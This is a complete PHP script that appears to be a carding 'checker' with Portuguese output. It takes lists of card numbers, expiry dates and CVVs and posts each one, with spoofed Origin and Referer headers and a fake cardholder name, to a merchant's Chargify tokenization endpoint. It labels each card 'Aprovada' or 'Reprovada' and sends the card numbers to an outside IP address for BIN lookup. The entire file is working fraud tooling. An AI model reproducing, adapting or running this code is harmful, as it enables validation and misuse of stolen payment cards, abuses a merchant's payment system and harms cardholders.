<?php
error_reporting(0);
ignore_user_abort();
session_start();

date_default_timezone_set('America/Sao_Paulo');

#############################################

function getStr($separa, $inicia, $fim, $contador){
  $nada = explode($inicia, $separa);
  $nada = explode($fim, $nada[$contador]);
  return $nada[0];
}

function multiexplode($delimiters, $string)
{
  $one = str_replace($delimiters, $delimiters[0], $string);
  $two = explode($delimiters[0], $one);
  return $two;
}

$lista = str_replace(array(" "), '/', $_GET['lista']);
$regex = str_replace(array(':',";","|",",","=>","-"," ",'/','|||'), "|", $lista);

if (!preg_match("/[0-9]{15,16}\|[0-9]{2}\|[0-9]{2,4}\|[0-9]{3,4}/", $regex,$lista)){
die('<span class="badge badge-danger">Reprovada</span> ➔ <span class="badge badge-danger">Lista inválida...</span> ➔ <span class="badge badge-warning">Suporte: @Awmtee</span><br>');
}

$lista = $lista[0];
$cc = explode("|", $lista)[0];
$mes = explode("|", $lista)[1];
$ano = explode("|", $lista)[2];
$cvv = explode("|", $lista)[3];

if (strlen($mes) == 1){
  $mes = "0$mes";
}

if (strlen($ano) == 2){
  $ano = "20$ano";
}

/*if (strlen($mes) == 1){
  $mes = "0$mes";
}

if (strlen($ano) == 4){
  $ano = substr($ano, 2);
}*/

function ln($size){
    $str = '';
    $numbes = '0123456789abcdef';
    for ($i=0; $i < $size; $i++) { 
       $str.= $numbes[rand(0, strlen($numbes) - 1)];
    }
    return $str;
}

$rand = rand(2,5);

sleep($rand);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, "https://bitmovin-ri-usd.chargify.com/js/tokens.json");
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "POST");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, 1);
curl_setopt($ch, CURLOPT_USERAGENT, $_SERVER['HTTP_USER_AGENT']);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'content-type: application/json',
'Host: bitmovin-ri-usd.chargify.com',
'Origin: https://js.chargify.com',
'Referer: https://js.chargify.com/'));
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_POST, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
curl_setopt($ch, CURLOPT_POSTFIELDS, '{"key":"chjs_y3b4wjvmm85dy5469g9n9bpb","revision":"2022-09-02","credit_card":{"first_name":"gabrieal silva","last_name":"mota","full_number":"'.$cc.'","expiration_month":"'.$mes.'","expiration_year":"'.$ano.'","cvv":"'.$cvv.'","device_data":""},"origin":"https://bitmovin.com"}');
$pay = curl_exec($ch);

$erro = getStr($pay, '"errors":"','"' , 1);

if(strpos($pay, '"token":"tok_')){

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, "http://20.226.88.51/infobin.php?cc=$cc");
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "GET");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, 1);
curl_setopt($ch, CURLOPT_USERAGENT, $_SERVER['HTTP_USER_AGENT']);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36'));
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_POST, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
$infobin = curl_exec($ch);

die('<span class="badge badge-success">Aprovada</span> ➔ <span class="badge badge-light">'.$lista.' '.$infobin.'</span> ➔ <span class="badge badge-success">Cartão verificado com sucesso.</span> ➔ <span class="badge badge-warning">Suporte: @Awmtee</span><br>');

}
elseif(strpos($pay, 'Exceeded maximum allowable attempts')) {
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, "http://20.226.88.51/infobin.php?cc=$cc");
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "GET");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, 1);
curl_setopt($ch, CURLOPT_USERAGENT, $_SERVER['HTTP_USER_AGENT']);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36'));
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_POST, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
$infobin = curl_exec($ch);

die('<span class="badge badge-danger">Reprovada</span> ➔ <span class="badge badge-light">'.$lista.' '.$infobin.'</span> ➔ <span class="badge badge-danger"> Excedeu o máximo de tentativas permitidas </span> ➔ <span class="badge badge-warning">Suporte: @Awmtee</span><br>');

}else{

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, "http://20.226.88.51/infobin.php?cc=$cc");
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "GET");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, 1);
curl_setopt($ch, CURLOPT_HTTPPROXYTUNNEL, 1);
curl_setopt($ch, CURLOPT_USERAGENT, $_SERVER['HTTP_USER_AGENT']);
curl_setopt($ch, CURLOPT_HTTPHEADER, array(
'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/106.0.0.0 Safari/537.36'));
curl_setopt($ch, CURLOPT_FOLLOWLOCATION, 1);
curl_setopt($ch, CURLOPT_POST, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, 0);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, 0);
$infobin = curl_exec($ch);

die('<span class="badge badge-danger">Reprovada</span> ➔ <span class="badge badge-light">'.$lista.' '.$infobin.'</span> ➔ <span class="badge badge-danger"> Autorização negada - '.$erro.' </span> ➔ <span class="badge badge-warning">Suporte: @Awmtee</span><br>');

}
?>